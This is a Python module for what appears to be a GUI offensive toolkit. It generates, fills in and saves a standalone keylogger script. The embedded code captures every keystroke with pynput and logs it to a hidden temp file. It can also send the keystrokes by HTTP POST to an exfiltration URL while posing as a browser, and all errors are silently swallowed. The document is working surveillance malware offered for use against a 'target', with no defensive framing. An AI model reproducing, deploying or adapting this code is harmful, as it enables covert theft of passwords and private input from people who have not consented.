"""Keylogger generator: standalone pynput-based logger with optional exfil."""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

KEYLOGGER_SRC = r'''#!/usr/bin/env python3
"""Keylogger - logs keystrokes to a file, optionally exfils over HTTP."""
import sys, time, threading

LOG = "__LOGPATH__"
EXFIL_URL = "__EXFIL__"   # POST endpoint, or empty to keep local
INTERVAL = __INTERVAL__

try:
    from pynput import keyboard
except ImportError:
    sys.exit("pip install pynput")

buffer = []
lock = threading.Lock()


def flush():
    with lock:
        if not buffer:
            return
        data = "".join(buffer)
        buffer.clear()
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(data)
    except Exception:
        pass
    if EXFIL_URL:
        try:
            import urllib.request
            req = urllib.request.Request(EXFIL_URL, data=data.encode(),
                                         headers={"User-Agent": "Mozilla/5.0"})
            urllib.request.urlopen(req, timeout=8)
        except Exception:
            pass


def on_press(key):
    try:
        buffer.append(key.char)
    except AttributeError:
        buffer.append(f"[{key.name}]")
    if key == keyboard.Key.enter:
        buffer.append("\n")


def reporter():
    while True:
        time.sleep(INTERVAL)
        flush()


threading.Thread(target=reporter, daemon=True).start()
with keyboard.Listener(on_press=on_press) as listener:
    try:
        listener.join()
    finally:
        flush()
'''


def render(logpath: str, exfil: str, interval: str) -> str:
    return (KEYLOGGER_SRC
            .replace("__LOGPATH__", logpath)
            .replace("__EXFIL__", exfil)
            .replace("__INTERVAL__", interval))


class KeyloggerTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Keylog",
                         "Generate a standalone keylogger with optional HTTP "
                         "exfiltration. Requires pynput on the target.")
        self.add_input(12)
        self.input.insert("1.0", "# generated keylogger source appears here")

        self.label("log path")
        self.logpath = self.entry(20)
        self.logpath.insert(0, "/tmp/.kl.log")
        self.label("exfil url")
        self.exfil = self.entry(22)
        self.label("flush s")
        self.interval = self.entry(5)
        self.interval.insert(0, "60")

        self.button("Generate", self.do_generate)
        self.button("Save", self.do_save)
        self.button("Clear", self.clear)

        self.log("[keylog] pynput-based. leave exfil empty for local-only. "
                 "requires pip install pynput on target.")

    def do_generate(self):
        path = self.logpath.get().strip() or "/tmp/.kl.log"
        exfil = self.exfil.get().strip()
        interval = self.interval.get().strip() or "60"
        if not interval.isdigit():
            self.log("[!] interval must be numeric")
            return
        src = render(path, exfil, interval)
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)
        self.log(f"[+] keylogger rendered -> log={path} "
                 f"exfil={'on' if exfil else 'off'} interval={interval}s")

    def do_save(self):
        src = self.get_input()
        if "pynput" not in src:
            self.log("[!] generate first")
            return
        path = filedialog.asksaveasfilename(
            initialfile="keylogger.py", defaultextension=".py",
            filetypes=[("python", "*.py"), ("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(src)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")
